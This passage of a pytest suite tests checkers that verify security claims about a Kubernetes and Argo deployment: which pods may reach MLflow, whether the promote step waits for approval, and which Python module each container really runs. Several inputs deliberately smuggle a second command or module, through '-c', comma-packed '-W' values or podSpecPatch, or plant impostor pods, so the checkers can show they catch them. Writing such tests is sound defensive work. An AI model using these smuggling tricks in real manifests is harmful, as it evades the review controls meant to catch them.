        mod._OVERRIDES[rel] = mod._text(rel) + "\n# a note\n"
        with pytest.raises(ValueError, match="EXPECTED_NETPOL_SHA256"):
            mod.only_the_pipelines_pods_reach_mlflow()
    finally:
        mod._OVERRIDES.clear()


def test_an_unlisted_kind_is_reported_as_unreadable():
    """An object of a kind PERMITTED_KINDS does not name may or may not be
    namespaced, so both checks that read the namespace say they cannot judge
    the tree rather than report its claims false."""
    mod = _infra_module()
    try:
        mod._CREATED["k8s/settings.yaml"] = (
            "apiVersion: v1\nkind: ConfigMap\n"
            "metadata: {name: settings, namespace: fleetrb}\n")
        for predicate in (mod.the_namespace_enforces_restricted_pod_security,
                          mod.only_the_pipelines_pods_reach_mlflow):
            with pytest.raises(ValueError, match="not judged"):
                predicate()
    finally:
        mod._CREATED.clear()


def test_an_api_version_that_is_not_a_string_is_refused():
    """An apiVersion written as a list or a mapping is a manifest the reader
    cannot read, and it says so with the ValueError main() reports, not a
    TypeError past it."""
    mod = _infra_module()
    try:
        for version in ("[v1]", "{v: 1}"):
            mod._CREATED["k8s/odd.yaml"] = (
                "apiVersion: %s\nkind: ServiceAccount\n"
                "metadata: {name: odd, namespace: fleetrb}\n" % version)
            with pytest.raises(ValueError, match="apiVersion is not a string"):
                mod._k8s_documents()
    finally:
        mod._CREATED.clear()


def test_kubernetes_defaults_written_out_keep_the_mlflow_and_approval_claims():
    """Values that change neither which pods reach MLflow nor whether promote
    waits for approval (the Service type ClusterIP, sessionAffinity None,
    internalTrafficPolicy Cluster, a port's name, protocol TCP and a
    targetPort equal to the port, a label on the MLflow Deployment itself,
    dnsPolicy ClusterFirst, a Workflow deadline and a promote retry), written
    out or left out leave each check holding the tree, and a port name or the
    Service type written before or after the rest leaves every MLflow
    falsifier aimed at text that is still there."""
    mod = _infra_module()
    benign = [
        ("k8s/mlflow.yaml", "  name: mlflow\n  namespace: fleetrb\nspec:\n"
         "  replicas: 1", "  name: mlflow\n  namespace: fleetrb\n"
         "  labels:\n    app: mlflow\nspec:\n  replicas: 1"),
        ("k8s/mlflow.yaml", "spec:\n  selector:\n    app: mlflow\n",
         "spec:\n  type: ClusterIP\n  selector:\n    app: mlflow\n"),
        ("k8s/mlflow.yaml", "    - port: 5000\n      targetPort: 5000\n",
         "    - name: http\n      port: 5000\n      protocol: TCP\n"
         "      targetPort: 5000\n"),
        ("k8s/mlflow.yaml", "    - port: 5000\n      targetPort: 5000\n",
         "    - port: 5000\n"),
        ("k8s/mlflow.yaml", "      targetPort: 5000\n",
         "      targetPort: 5000\n  type: ClusterIP\n  sessionAffinity: None\n"
         "  internalTrafficPolicy: Cluster\n"),
        ("k8s/fleet.yaml", "      serviceAccountName: robot\n",
         "      serviceAccountName: robot\n      dnsPolicy: ClusterFirst\n"),
        ("k8s/pipeline-workflow.yaml", "  entrypoint: pipeline\n",
         "  entrypoint: pipeline\n  activeDeadlineSeconds: 3600\n"),
        ("k8s/pipeline-workflow.yaml",
         "    - name: promote\n      serviceAccountName: release\n",
         "    - name: promote\n      retryStrategy: {limit: 2}\n"
         "      serviceAccountName: release\n"),
    ]
    try:
        for rel, before, after in benign:
            text = mod._text(rel)
            assert text.count(before) == 1, (rel, before)
            mod._OVERRIDES[rel] = text.replace(before, after)
            assert mod.only_the_pipelines_pods_reach_mlflow(), after
            assert mod.the_promote_step_runs_as_release_and_approval_suspends(), after
            mod._OVERRIDES.clear()
    finally:
        mod._OVERRIDES.clear()
    text = mod._text("k8s/mlflow.yaml")
    spellings = [
        text.replace("    - port: 5000\n", "    - name: http\n      port: 5000\n"),
        text.replace("spec:\n  selector:\n    app: mlflow\n",
                     "spec:\n  type: ClusterIP\n  selector:\n    app: mlflow\n"),
        text.replace("      targetPort: 5000\n",
                     "      targetPort: 5000\n  type: ClusterIP\n"),
    ]
    assert all(spelled != text for spelled in spellings)
    [aimed] = [f for name, _, _, _, f in mod.INVARIANTS
               if name == "only the pipeline's pods reach MLflow"]
    for spelled in spellings:
        for rel, before, _ in aimed:
            if rel == "k8s/mlflow.yaml" and before is not None:
                assert spelled.count(before) == 1, (before, spelled)


def test_the_mlflow_client_label_counts_only_where_it_reaches_a_pod():
    """The client label on a Deployment's own metadata reaches no pod and
    leaves the check holding; the same label on its pod template admits the
    fleet to MLflow and fails it."""
    mod = _infra_module()
    rel = "k8s/fleet.yaml"
    label = '        fleetrb.io/mlflow-client: "true"\n'
    text = mod._text(rel)
    own = text.replace("  name: fleet\n  namespace: fleetrb\n",
                       "  name: fleet\n  namespace: fleetrb\n  labels:\n"
                       + label[4:], 1)
    template = text.replace("      labels:\n        app: robot\n",
                            "      labels:\n        app: robot\n" + label, 1)
    assert own != text and template != text
    try:
        mod._OVERRIDES[rel] = own
        assert mod.only_the_pipelines_pods_reach_mlflow()
        mod._OVERRIDES[rel] = template
        assert not mod.only_the_pipelines_pods_reach_mlflow()
    finally:
        mod._OVERRIDES.clear()


def test_a_pods_own_labels_count_where_a_pod_is_permitted(monkeypatch):
    """A Pod's own labels select it, so once Pod is a permitted kind a bare
    Pod labeled app: mlflow is a second MLflow server, and one carrying the
    client label is a second MLflow client."""
    mod = _infra_module()
    monkeypatch.setattr(mod, "PERMITTED_KINDS",
                        mod.PERMITTED_KINDS | {("v1", "Pod")})
    assert mod.only_the_pipelines_pods_reach_mlflow()
    try:
        mod._CREATED["k8s/pod.yaml"] = (
            "apiVersion: v1\nkind: Pod\nmetadata:\n  name: shadow\n"
            "  namespace: fleetrb\n  labels: {app: mlflow}\nspec:\n"
            "  containers:\n    - name: shadow\n"
            "      image: IMAGE_URI@sha256:IMAGE_DIGEST\n")
        assert not mod.only_the_pipelines_pods_reach_mlflow()
        mod._CREATED["k8s/pod.yaml"] = (
            "apiVersion: v1\nkind: Pod\nmetadata:\n  name: caller\n"
            "  namespace: fleetrb\n  labels: {fleetrb.io/mlflow-client: 'true'}\n"
            "spec:\n  automountServiceAccountToken: false\n"
            "  containers:\n    - name: caller\n"
            "      image: IMAGE_URI@sha256:IMAGE_DIGEST\n")
        assert not mod.only_the_pipelines_pods_reach_mlflow()
    finally:
        mod._CREATED.clear()


def test_a_template_name_that_is_not_a_string_is_refused():
    """A template named by a list or a mapping is a Workflow the approval
    check cannot read, and it says so with the ValueError main() reports,
    not a TypeError past it."""
    mod = _infra_module()
    rel = "k8s/pipeline-workflow.yaml"
    try:
        for name in ("[approve]", "{a: 1}"):
            mod._OVERRIDES[rel] = mod._text(rel).replace(
                "    - name: approve\n", "    - name: %s\n" % name, 1)
            with pytest.raises(ValueError, match="name is not a string"):
                mod.the_promote_step_runs_as_release_and_approval_suspends()
    finally:
        mod._OVERRIDES.clear()


def test_the_permitted_kinds_are_exactly_the_nine_named():
    """The namespace claims rest on this set: every member but the Namespace
    is namespaced, and a kind added to it is a decision this test makes
    visible."""
    mod = _infra_module()
    assert mod.PERMITTED_KINDS == {
        ("v1", "Namespace"), ("v1", "ServiceAccount"), ("v1", "Secret"),
        ("v1", "Service"), ("apps/v1", "Deployment"),
        ("rbac.authorization.k8s.io/v1", "Role"),
        ("rbac.authorization.k8s.io/v1", "RoleBinding"),
        ("networking.k8s.io/v1", "NetworkPolicy"),
        ("argoproj.io/v1alpha1", "Workflow")}


def test_the_workflow_carries_exactly_the_fields_named():
    """The approval claim rests on these lists: no spec field or template
    field outside them adds a step, a cache or a source of code, and a field
    added to either is a decision this test makes visible."""
    mod = _infra_module()
    assert mod.WORKFLOW_SPEC_FIELDS == {
        "serviceAccountName", "automountServiceAccountToken", "executor",
        "podMetadata", "entrypoint", "securityContext", "templates",
        "activeDeadlineSeconds"}
    assert mod.TEMPLATE_OPTIONS == {
        "retryStrategy", "activeDeadlineSeconds"}
    assert mod.TEMPLATE_FIELDS == {
        "pipeline": {"name", "steps"},
        "train": {"name", "container"},
        "evaluate": {"name", "container"},
        "register": {"name", "container"},
        "approve": {"name", "suspend"},
        "promote": {"name", "serviceAccountName", "container"}}


def test_a_module_is_read_only_where_python_reads_it():
    """`-m` names a module where Python reads it: after the interpreter and
    any options that only set a flag. A `-c`, a script, `-` or an unknown
    long option before it runs something else, and the command is reported;
    in args: a leading interpreter is a script path. Each list element is
    one argument, commas and all."""
    mod = _load_script("check_k8s_commands")
    for command in ("python3 -m fleet.entrypoint",
                    "python3 -u -m fleet.entrypoint",
                    "python3 -I -m fleet.entrypoint",
                    "python3 -X dev -m fleet.entrypoint",
                    "python3 -Xdev -W ignore -m fleet.entrypoint",
                    "python3 -uB -m fleet.entrypoint",
                    "python3 -um fleet.entrypoint",
                    "python3 -mfleet.entrypoint",
                    "python3 --check-hash-based-pycs default -m fleet.entrypoint"):
        assert mod.module_of(command.split()) == "fleet.entrypoint", command
    assert mod.module_of(["python3", "-W", "ignore,default", "-m",
                          "fleet.entrypoint"]) == "fleet.entrypoint"
    assert mod.module_of(["-m", "fleet.entrypoint"],
                         interpreter=False) == "fleet.entrypoint"
    for command in ("python3 -c import -m registry.entrypoint",
                    "python3 fleet/x.py -m registry.entrypoint",
                    "python3 - -m registry.entrypoint",
                    "python3 -- -m registry.entrypoint",
                    "python3 -h -m registry.entrypoint",
                    "python3 --version -m registry.entrypoint",
                    "python3 --check-hash-based-pycs -m registry.entrypoint",
                    "python3 --check-hash-based-pycs bogus -m registry.entrypoint",
                    "-m registry.entrypoint",
                    "/bin/sh -m registry.entrypoint"):
        assert mod.module_of(command.split()) is None, command
    assert mod.module_of(["python3", "-m", "registry.entrypoint"],
                         interpreter=False) is None
    # A comma inside one argument does not split it: Python reads the -W
    # value whole and runs the module after it.
    assert mod.module_of(["python3", "-W", "ignore,-m,registry.entrypoint",
                          "-m", "fleet.entrypoint"]) == "fleet.entrypoint"
    assert mod.module_of(["python3", "-X", "dev,-m",
                          "fleet.entrypoint"]) is None
    assert mod.module_of(["python3,-m,fleet.entrypoint"]) is None
    assert mod.unexamined(
        'command: ["python3,-m,fleet.entrypoint"]\n') == [
            "python3,-m,fleet.entrypoint"]
    assert mod.modules(
        'command: ["python3", "-W", "ignore,-m,registry.entrypoint",'
        ' "-m", "fleet.entrypoint"]\n') == ["fleet.entrypoint"]
    assert mod.unexamined(
        'command: ["python3", "-u"]\nargs: ["-m", "registry.entrypoint"]\n'
    ) == []
    assert mod.unexamined(
        'command: ["python3"]\n'
        'args: ["python3", "-m", "registry.entrypoint"]\n') == ["python3"]
    assert mod.modules(
        'command: ["python3"]\n'
        'args: ["python3", "-m", "registry.entrypoint"]\n') == []
    assert mod.modules(
        'command: ["python3", "-m", "fleet.entrypoint"]\n'
        'args: ["-m", "registry.entrypoint"]\n') == ["fleet.entrypoint"]
    assert mod.modules('args: ["-m", "registry.entrypoint"]\n') == [
        "registry.entrypoint"]
    assert mod.unexamined(
        'command: ["python3", "-c", "import os", "-m", "registry.entrypoint"]\n'
    ) == ["python3, -c, import os, -m, registry.entrypoint"]
    assert mod.unexamined(
        'command: ["python3"]\n'
        'args: ["-c", "import os", "-m", "registry.entrypoint"]\n'
    ) == ["python3"]


def test_the_command_check_fails_on_a_missing_module_named_in_args(
        tmp_path, capsys):
    """A module named only in `args:` after a bare interpreter is the module
    the container runs, and the check fails when it does not exist."""
    mod = _load_script("check_k8s_commands")
    (tmp_path / "job.yaml").write_text(
        "spec:\n  containers:\n    - name: job\n"
        "      image: x@sha256:y\n"
        '      command: ["python3"]\n'
        '      args: ["-m", "fleet.does_not_exist"]\n')
    mod.K8S = tmp_path
    with pytest.raises(SystemExit) as stop:
        mod.main()
    assert stop.value.code == 1
    said = capsys.readouterr().out
    assert "fleet.does_not_exist does not exist and is not declared" in said
    assert "checked 1 module commands" in said, said


def test_a_module_name_python_cannot_import_resolves_to_nothing():
    """`python -m` imports only a dotted name of identifiers, so a path, an
    empty part or a leading or trailing dot resolves to nothing even where
    the file it spells exists."""
    mod = _load_script("check_k8s_commands")
    assert mod.resolves("experiments.m1_rollback")
    for name in ("experiments/m1_rollback", "experiments..m1_rollback",
                 ".experiments.m1_rollback", "experiments.m1_rollback.",
                 "experiments.m1-rollback"):
        assert not mod.resolves(name), name


def test_the_command_check_cannot_read_an_argument_that_is_not_a_string(
        tmp_path, capsys):
    """Kubernetes takes command and args as lists of strings; a number, a
    null or a YAML boolean in one is a manifest this check reports it cannot
    read, not one it reads as the text of that value."""
    mod = _load_script("check_k8s_commands")
    mod.K8S = tmp_path
    for value in ("5", "~", "on"):
        (tmp_path / "job.yaml").write_text(
            "spec:\n  containers:\n    - name: job\n"
            "      image: x@sha256:y\n"
            "      command: [python3, -m, fleet.entrypoint, %s]\n" % value)
        with pytest.raises(SystemExit) as stop:
            mod.main()
        assert stop.value.code == 1
        said = capsys.readouterr().out
        assert "element that is not a string" in said, said
        assert "so this check cannot read it" in said, said


def test_a_merge_key_is_refused_by_both_checkers():
    """kubectl expands `<<`; neither loader does, so each refuses it by name
    and does not read a mapping the cluster would read differently."""
    text = ("apiVersion: v1\nkind: ConfigMap\nmetadata: &m {name: a}\n"
            "data:\n  <<: {x: y}\n")
    mod = _infra_module()
    try:
        mod._CREATED["k8s/merged.yaml"] = text
        with pytest.raises(ValueError, match="merge key"):
            mod._manifest("k8s/merged.yaml")
    finally:
        mod._CREATED.clear()
    with pytest.raises(ValueError, match="merge key"):
        _load_script("check_k8s_commands")._containers(text)


def test_two_objects_of_one_kind_and_name_are_refused():
    """kubectl keeps the last of two objects sharing kind, namespace and
    name, so the reader refuses the pair, in one file or two, and still
    reads two objects that differ in any one of the three."""
    mod = _infra_module()
    account = ("apiVersion: v1\nkind: ServiceAccount\n"
               "metadata: {name: %s, namespace: %s}\n")
    try:
        mod._CREATED["k8s/zz-again.yaml"] = account % ("robot", "fleetrb")
        with pytest.raises(ValueError, match="both declare"):
            mod._k8s_documents()
        mod._CREATED["k8s/zz-again.yaml"] = (account % ("other", "fleetrb")
                                             + "---\n"
                                             + account % ("other", "elsewhere"))
        assert len([d for _, d in mod._k8s_documents()
                    if _at_name(d) == "other"]) == 2
    finally:
        mod._CREATED.clear()


def _at_name(doc):
    return (doc.get("metadata") or {}).get("name")


def test_a_list_item_with_no_kind_is_refused():
    """kubectl applies each item of a list as an object of its own, so the
    reader expands them, and an item with no kind is one it cannot place."""
    mod = _infra_module()
    try:
        mod._CREATED["k8s/listed.yaml"] = (
            "apiVersion: v1\nkind: List\nitems:\n"
            "  - apiVersion: v1\n    kind: ServiceAccount\n"
            "    metadata: {name: listed, namespace: fleetrb}\n")
        kinds = [(rel, d["kind"]) for rel, d in mod._k8s_documents()
                 if rel == "k8s/listed.yaml"]
        assert kinds == [("k8s/listed.yaml", "ServiceAccount")], kinds
        mod._CREATED["k8s/listed.yaml"] = (
            "apiVersion: v1\nkind: List\nitems:\n"
            "  - metadata: {name: nokind}\n")
        with pytest.raises(ValueError, match="no kind"):
            list(mod._k8s_documents())
    finally:
        mod._CREATED.clear()


def test_a_pod_rewrite_is_refused_by_the_command_check():
    """A command carried in podSpecPatch or templateDefaults is applied by
    Argo and written nowhere the check reads, so the manifest is refused."""
    k8s = _load_script("check_k8s_commands")
    for field, value in (
            ("podSpecPatch",
             "'{\"containers\": [{\"name\": \"main\", "
             "\"command\": [\"python3\", \"-m\", \"ghost\"]}]}'"),
            ("templateDefaults",
             "{container: {command: [python3, -m, ghost]}}")):
        text = ("apiVersion: argoproj.io/v1alpha1\nkind: Workflow\n"
                "spec:\n  %s: %s\n" % (field, value))
        with pytest.raises(ValueError, match=field):
            k8s._containers(text)


def test_the_heredoc_scanners_only_advance_on_a_real_index(monkeypatch):
    """Both HCL scanners set their index only from an advancing index.

    `if end is not None: i = end` would trust the value to be an index. A
    `_skip_heredoc` neutralized to `return True` satisfies `True is not None`,
    so the scan index would be reset to 1 on every heredoc and the
    accumulator would grow without bound.

    Patched at the binding the code resolves. `_heredoc_jump` calls the module
    global `_skip_heredoc`, so `mod._skip_heredoc` is what matters; patching
    anything else would leave the real function in place and this test would
    pass against a no-op.
    """
    mod = _infra_module()
    text = 'x = <<EOT\nbody\nEOT\n'

    real = mod._heredoc_jump(text, 4)
    assert isinstance(real, int) and real > 4, (
        "the unpatched helper no longer returns an advancing index, so the "
        "refusals below prove nothing: %r" % (real,))

    # Every value that is not an advancing index is refused. `True` is the one
    # that caused the outage; `0`, `4` and a negative are the other ways a
    # loop fails to progress, and a bare `is not None` accepts all four.
    for bad in (True, 0, 4, -1, "4", 3.9):
        monkeypatch.setattr(mod, "_skip_heredoc", lambda t, i, _b=bad: _b)
        assert mod._heredoc_jump(text, 4) is None, (
            "%r was accepted as a place to continue scanning from 4" % (bad,))

    # The scanners terminate with the helper neutralized, which is the
    # property the outage was the absence of. Asserted on the real
    # terraform/variables.tf, because a two-line fixture terminates either way.
    #
    # The bound keeps this safe. This block neutralizes the helper and then
    # runs the loop whose non-termination is the defect. If the guard above
    # ever regresses, the loop does not fail here; it spins, appending to
    # `out` forever, until memory runs out. A test for an unbounded loop
    # that is itself unbounded reproduces the failure instead of reporting
    # it.
    #
    # The bound is a call counter and not a clock. A wall-clock timeout is not
    # a bound on memory, and bounding it with a subprocess would add
    # `subprocess` to this file, moving the published bandit B404 figure for a
    # reason that has nothing to do with the tree. A counting spy needs no
    # import and bounds the loop absolutely, because a correct scanner probes
    # each `<<` exactly once, so the cap is never approached, and a regressed
    # one re-probes a single index forever and trips it on the very next call.
    # An unbounded hang becomes a loud failure.
    root = pathlib.Path(__file__).resolve().parent.parent
    hcl = (root / "terraform" / "variables.tf").read_text()
    assert "<<" in hcl, "variables.tf has no heredoc, so this proves nothing"
    openings = hcl.count("<<")

    def _bounded_true(calls=[0], cap=openings * 4 + 16):
        def spy(text, i):
            calls[0] += 1
            if calls[0] > cap:
                raise AssertionError(
                    "the scanner probed _skip_heredoc %d times for a file "
                    "with %d heredoc openings, so it is not advancing: the "
                    "`type(end) is int and end > i` guard in _heredoc_jump "
                    "has regressed and this loop no longer terminates"
                    % (calls[0], openings))
            return True
        return spy

    # 1. The comment blanker.
    monkeypatch.setattr(mod, "_skip_heredoc", _bounded_true())
    blanked = mod._without_hcl_comments(hcl)
    assert len(blanked) == len(hcl), (
        "the blanker must preserve length; with the helper neutralized it "
        "used to grow without bound instead")

    # 2. And the brace counter. Both scanners take their index from
    #    _heredoc_jump and the docstring above says "both", so the brace
    #    counter is run too: a regression reached through `_hcl_blocks` needs
    #    an assertion in front of it.
    monkeypatch.setattr(mod, "_skip_heredoc", _bounded_true())
    blocks = mod._hcl_blocks(hcl, "variable")
    assert isinstance(blocks, list), (
        "the brace counter did not return a list of blocks: %r" % (blocks,))

    # 3. And the bound is itself proved to fire, because a bound that has
    #    never stopped anything is a comment. The refusals in part 1 above
    #    guard `_heredoc_jump` and would fail FIRST if its guard regressed,
    #    so simply breaking the guard never exercises the cap. The failure
    #    form is therefore reproduced directly here: a `_heredoc_jump` that
    #    accepts whatever `_skip_heredoc` returns, the `is not None` shape.
    #    What must happen is a loud failure and not a hang.
    def _jump_accepting_any_non_none(text, i):
        end = mod._skip_heredoc(text, i)
        return end if end is not None else None

    monkeypatch.setattr(mod, "_skip_heredoc", _bounded_true())
    monkeypatch.setattr(mod, "_heredoc_jump", _jump_accepting_any_non_none)
    try:
        mod._without_hcl_comments(hcl)
    except (RuntimeError, AssertionError) as exc:
        # Two bounds, either of which is a pass, and they are not the same
        # bound. RuntimeError is `_resume_at` in the scanner itself, which is
        # the one that holds in PRODUCTION and when `_heredoc_jump` has been
        # replaced wholesale. AssertionError is the counting spy above, which
        # is what keeps THIS TEST bounded if `_resume_at` is ever removed.
        # Accepting either means neither can be deleted silently: with both
        # gone this block hangs.
        assert ("not an advancing index" in str(exc)
                or "not advancing" in str(exc)), (
            "the loop was stopped by something other than either bound: %s"
            % exc)
    else:
        raise AssertionError(
            "the blanker returned with a non-advancing _heredoc_jump in "
            "place, so neither the scanner's own guard nor the cap above "
            "fires -- this test would hang rather than fail if the real "
            "guard regressed")


def test_the_hcl_scanners_refuse_a_non_advancing_index_at_the_loop(monkeypatch):
    """The bound sits at the loops that trust `_heredoc_jump`.

    `_heredoc_jump` already refuses every non-advancing value, and
    `test_the_heredoc_scanners_only_advance_on_a_real_index` pins that. But a
    loop that takes its index from a function is only as bounded as that
    function: if the whole of `_heredoc_jump` is replaced with `return True`,
    no guard inside it survives, because there is no longer a `_heredoc_jump`,
    and both scanners spin on index 1.

    `_resume_at` puts the bound AT THE LOOP, where it holds whatever
    `_heredoc_jump` has become: with `_heredoc_jump` neutralized to `return
    True`, `scripts/check_infra_claims.py` raises a named RuntimeError at once
    instead of climbing to the cap.
    """
    mod = _infra_module()

    # Every value that is not an advancing index raises. `True` is the sharp
    # case; `bool` is a subclass of `int`, so an `isinstance` check here would
    # accept it at any index and a `> i` check alone would accept it at i ==
    # 0. The index matters and `i=5` alone hides the one case that bites.
    # `isinstance(True, int)` is True, so an isinstance weakening accepts
    # `True`, but ONLY where `True > i` holds, which is i == 0 and nowhere
    # else. Probing at i=5 refuses True under both spellings; i=0 is the probe
    # that separates them, and a heredoc at offset 0 is a real file.
    for bad, at in ((True, 0), (True, 5), (0, 0), (0, 5), (5, 5),
                    (-1, 5), ("5", 5), (4.9, 5), (None, 5), (1, 1)):
        try:
            mod._resume_at(bad, at, "test")
        except RuntimeError as exc:
            assert "not an advancing index" in str(exc), (
                "%r at index %d was refused by something other than the "
                "guard: %s" % (bad, at, exc))
        else:
            raise AssertionError(
                "%r was accepted as a place to resume scanning from %d, so "
                "the loop would spin on it. `type(end) is int` is what "
                "refuses True here; isinstance() would accept it at index 0."
                % (bad, at))

    # A real advance is returned unchanged, or the checker refuses its own
    # tree and the refusals above would be satisfied by a function that always
    # raises.
    assert mod._resume_at(9, 5, "test") == 9

    # Both scanners route through it. Asserting on `_resume_at` alone would
    # pass against a tree where neither loop called it. The neutralization is
    # `return True`, applied to the binding each scanner actually resolves.
    root = pathlib.Path(__file__).resolve().parent.parent
    hcl = (root / "terraform" / "variables.tf").read_text()
    assert "<<" in hcl, "variables.tf has no heredoc, so this proves nothing"
    # The stub counts its own calls, because this test removes the only thing
    # stopping these loops and must not become the hang it is testing for. If
    # `_resume_at` is ever mutated away, as the sweep does, the loops below
    # spin, and without this cap the sweep would hang and report nothing. The
    # test above carries the same cap for the same reason.
    openings = hcl.count("<<")

    def _capped_true(calls=[0], cap=openings * 4 + 16):
        def stub(text, i):
            calls[0] += 1
            if calls[0] > cap:
                raise AssertionError(
                    "the scanner probed _heredoc_jump %d times for a file "
                    "with %d heredoc openings: it is not advancing and "
                    "_resume_at is not stopping it" % (calls[0], openings))
            return True
        return stub

    for name, call in (("comment blanker",
                        lambda: mod._without_hcl_comments(hcl)),
                       ("brace counter",
                        lambda: mod._hcl_blocks(hcl, "variable"))):
        monkeypatch.setattr(mod, "_heredoc_jump", _capped_true())
        try:
            call()
        except RuntimeError as exc:
            assert name in str(exc), (
                "the %s raised, but not from its own guard: %s" % (name, exc))
        else:
            raise AssertionError(
                "the %s completed with _heredoc_jump neutralized to `return "
                "True`, so it is not bounded at the loop and would spin if "
                "the helper were ever replaced" % name)


def test_the_dirty_tree_refusal_runs_a_git_command_git_will_accept(tmp_path):
    """The dirty-tree refusal runs a git command git will accept.

    `-c` is a GLOBAL git option and belongs before `status`: after it git
    answers `unknown switch 'c'` and exits 129, and `tree_is_clean` reading
    any non-zero exit as "not a git work tree" would return CLEAN, so the
    function could never return False while README.md says "It refuses to
    start if the tree is dirty" and SAMPLE_RUN.md says the capture is taken
    from a clean checkout because of it.

    This test captures the argument list rather than the output, because the
    risk is in the argv and not in the parsing.
    """
    mod = _sweep_module()
    real_root = mod.ROOT

    class _Result:
        def __init__(self, out="", code=0, err=""):
            self.stdout, self.returncode, self.stderr = out, code, err

    class _Recorder:
        def __init__(self, result):
            self.result, self.argv = result, None

        def run(self, *a, **k):
            self.argv = a[0]
            return self.result

    real = mod.subprocess
    try:
        rec = _Recorder(_Result(""))
        mod.subprocess = rec
        mod.tree_is_clean()
        argv = rec.argv
        assert argv[0] == "git" and "status" in argv, argv
        # A global option before the subcommand. Written after it, git refuses
        # the whole invocation, which is not a parsing difference, it is the
        # command never running.
        for glob in ("-c", "-C"):
            assert glob in argv, argv
            assert argv.index(glob) < argv.index("status"), (
                "%s is a global git option and comes after the subcommand; "
                "git exits 129 on this and the refusal never runs: %r"
                % (glob, argv))

        # A failed git in a tree that has a .git must refuse, not pass.
        # This is the guard that catches a misplaced global option on the
        # first run: the check could not be performed, and answering "clean"
        # is how that goes unnoticed.
        #
        # Root is redirected and not asserted about. Asking whether this
        # checkout has a .git makes the test a claim about how the reader
        # obtained the repository: a zip download, or the clean copy the
        # shared checker makes to run the suite without a .env, has none, and
        # the assertion fails on a tree where nothing is wrong. Both branches
        # are exercised below against directories this test builds.
        with_git = tmp_path / "with-git"
        (with_git / ".git").mkdir(parents=True)
        mod.ROOT = with_git
        mod.subprocess = _Recorder(_Result("", 129, "error: unknown switch `c'"))
        clean, detail = mod.tree_is_clean()
        assert not clean, (
            "a `git status` that FAILED was reported as a clean tree: %r"
            % detail)
        assert "129" in detail, detail

        # The other half, or the rule above would be "refuse whenever git
        # fails" and would break every tarball download. No .git is a fair
        # reason to skip: there is no history to read.
        without_git = tmp_path / "no-git"
        without_git.mkdir()
        mod.ROOT = without_git
        clean, detail = mod.tree_is_clean()
        assert clean, (
            "a tree with no .git at all was refused rather than skipped: %r"
            % detail)
    finally:
        mod.subprocess = real
        mod.ROOT = real_root


def test_the_sweep_leaves_the_file_back_and_the_sentinel_gone(tmp_path,
                                                             monkeypatch):
    """Both end states. This is not a test of the order.

    It inspects the world after `restore_target` returns, where both things
    have happened whichever came first, so it cannot see an order; its
    sibling `test_the_sweep_clears_the_sentinel_only_after_the_file_is_back`
    records the sequence through patched fakes and is the one that pins it.
    A name that claims more than the body checks is the thing this suite
    exists to refuse, so the name says what is checked.
    """
    mod = _sweep_module()
    target = tmp_path / "thing.py"
    target.write_text("MUTANT\n")
    sentinel = tmp_path / ".mutation-sweep-mutating"
    sentinel.write_text("{}")
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    monkeypatch.setattr(mod, "SENTINEL", sentinel)

    mod.restore_target(target, "ORIGINAL\n")
    assert target.read_text() == "ORIGINAL\n", "the file did not come back"
    assert not sentinel.exists(), "the sentinel outlived the restore"


def test_a_killed_sweep_is_undone_by_the_signal_handler_it_installs(tmp_path,
                                                                    monkeypatch):
    """SIGTERM and SIGHUP run no `finally`, and they ARE catchable.

    The handler is a factory rather than a closure precisely so this test can
    exist: as a closure inside run_one it could only be exercised by killing a
    real sweep mid-patch, and nothing would have pinned it.

    `signal.raise_signal` AND `signal.signal` are patched on the module the
    code resolves, not on a copy: the handler must re-raise, and a test that
    let it would die of SIGTERM instead of reporting.
    """
    mod = _sweep_module()
    target = tmp_path / "thing.py"
    target.write_text("MUTANT\n")
    sentinel = tmp_path / ".mutation-sweep-mutating"
    sentinel.write_text("{}")
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    monkeypatch.setattr(mod, "SENTINEL", sentinel)

    raised, defaulted = [], []
    monkeypatch.setattr(mod.signal, "raise_signal", raised.append)
    monkeypatch.setattr(mod.signal, "signal",
                        lambda num, how: defaulted.append((num, how)))

    handler = mod.restoring_signal_handler(target, "ORIGINAL\n")
    handler(signal.SIGTERM, None)

    assert target.read_text() == "ORIGINAL\n", (
        "a catchable signal left the mutant on disk")
    assert not sentinel.exists()
    # It dies of what killed it. A handler that restores and then returns
    # swallows the signal: the sweep would carry on after a `kill`, which is
    # not what the caller asked for and is not what the docstring claims.
    assert raised == [signal.SIGTERM], (
        "the signal was not re-raised, so this handler absorbs a stop: %r"
        % raised)
    assert (signal.SIGTERM, signal.SIG_DFL) in defaulted, (
        "the signal was re-raised without first restoring the default "
        "disposition, which re-enters this handler: %r" % defaulted)


def test_a_killed_sweep_names_its_patch_and_the_next_run_undoes_it(tmp_path,
                                                                   monkeypatch):
    """A killed sweep's patch is named on disk, and the next run undoes it.

    Python's default disposition for SIGTERM terminates the process
    immediately, no `finally`, no `atexit`, no `__exit__`, and SIGKILL cannot
    be caught at all. An interrupted sweep would therefore leave a mutation in
    a tracked shipped module with nothing on disk naming it, and the `sha(p)
    != before` check could not fire because the process that runs it is gone.
    A further modified file is easy to miss in a `git status` that already
    lists many.

    Run against a temporary tree. ROOT and SENTINEL are redirected, so no part
    of this test can write into the repository it is testing.
    """
    mod = _sweep_module()
    entry = mod.MUTATIONS[0]
    original = (pathlib.Path(__file__).resolve().parent.parent
                / entry["file"]).read_text()
    assert entry["find"] in original, (
        "the first entry no longer matches its target, so the repair below "
        "would be proving nothing")

    target = tmp_path / entry["file"]
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(original)
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    monkeypatch.setattr(mod, "SENTINEL", tmp_path / ".mutation-sweep-mutating")

    # Exactly what run_one does before it patches, and then the kill: no
    # restore, no `finally`, nothing.
    mod._record_mutation(entry, original)
    target.write_text(original.replace(entry["find"], entry["replace"], 1))
    assert target.read_text() != original, "the mutation did not apply"
    assert mod.SENTINEL.exists(), "nothing on disk names the patched file"
    assert entry["file"] in mod.SENTINEL.read_text()

    ok, detail = mod.repair_interrupted_sweep()
    assert ok, detail
    assert target.read_text() == original, (
        "the mutation was not undone: %s" % detail)
    assert not mod.SENTINEL.exists(), "the sentinel outlived the repair"

    # A repair that cannot be proven right must not be applied. With the
    # recorded hash wrong, reversing the replacement no longer reproduces the
    # pre-sweep file, and writing something plausible would be worse than
    # stopping.
    mod._record_mutation(entry, original)
    target.write_text(original.replace(entry["find"], entry["replace"], 1))
    mod.SENTINEL.write_text(mod.SENTINEL.read_text().replace(
        hashlib.sha256(original.encode()).hexdigest(), "0" * 64))
